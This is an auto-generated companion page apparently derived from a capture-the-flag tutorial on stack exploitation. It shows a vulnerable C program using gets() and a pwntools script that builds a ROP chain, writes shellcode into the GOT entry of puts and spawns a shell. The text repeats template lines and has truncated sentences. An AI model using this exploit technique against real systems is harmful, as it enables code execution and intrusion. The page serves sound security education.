# ROP and Shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC87996159730023`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/reliable-shellcode/rop-and-shellcode.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/reliable-shellcode/rop-and-shellcode.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

{% file src="../../../.gitbook/assets/reliable\_shellcode-32.zip" caption="Reliable Shellcode - 32-bit" %} Super standard binary.

## Concept

{% file src="../../../.gitbook/assets/reliable\_shellcode-32.zip" caption="Reliable Shellcode - 32-bit" %} Super standard binary.

## Objective

Reproduce the documented solution for ROP and Shellcode and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Exploitation
- Exploitation (command 2)
- Final Exploit

## Tools

python, pwntools, file

## Phases

### exploitation: Source

{% file src="../../../.gitbook/assets/reliable\_shellcode-32.zip" caption="Reliable Shellcode - 32-bit" %} Super standard binary.

```c
#include 

void vuln() {
    char buffer[20];

    puts("Give me the input");

    gets(buffer);
}

int main() {
    vuln();

    return 0;
}
```

### exploitation: Exploitation

Let's get all the basic setup done. Now we're going to do something interesting - we are going to call gets again. Most importantly, we will tell gets to write the data it receives to a section of the binary. We need somewhere both readable and writeable, so I choose the GOT. We pass a GOT entry to gets, and when it receives the shellcode we send it will write the shellcode into the GOT. Now we know _exactly where the shellcode is_. To top it all off, we set the return address of our call to get

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
p = process()
```

**Expected:** return address of our call to gets to where we wrote the shellcode, perfectly executing what we just inputted.

### exploitation: Exploitation (command 2)

Let's get all the basic setup done. Now we're going to do something interesting - we are going to call gets again. Most importantly, we will tell gets to write the data it receives to a section of the binary. We need somewhere both readable and writeable, so I choose the GOT. We pass a GOT entry to gets, and when it receives the shellcode we send it will write the shellcode into the GOT. Now we know _exactly where the shellcode is_. To top it all off, we set the return address of our call to get

```python
rop = ROP(elf)

rop.raw('A' * 32)
rop.gets(elf.got['puts'])      # Call gets, writing to the GOT entry of puts
rop.raw(elf.got['puts'])       # now our shellcode is written there, we can continue execution from there

p.recvline()
p.sendline(rop.chain())

p.sendline(asm(shellcraft.sh()))

p.interactive()
```

**Expected:** return address of our call to gets to where we wrote the shellcode, perfectly executing what we just inputted.

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
p = process()

rop = ROP(elf)

rop.raw('A' * 32)
rop.gets(elf.got['puts'])      # Call gets, writing to the GOT entry of puts
rop.raw(elf.got['puts'])       # now our shellcode is written there, we can continue execution from there

p.recvline()
p.sendline(rop.chain())

p.sendline(asm(shellcraft.sh()))

p.interactive()
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/reliable-shellcode/rop-and-shellcode.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/reliable-shellcode/rop-and-shellcode.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
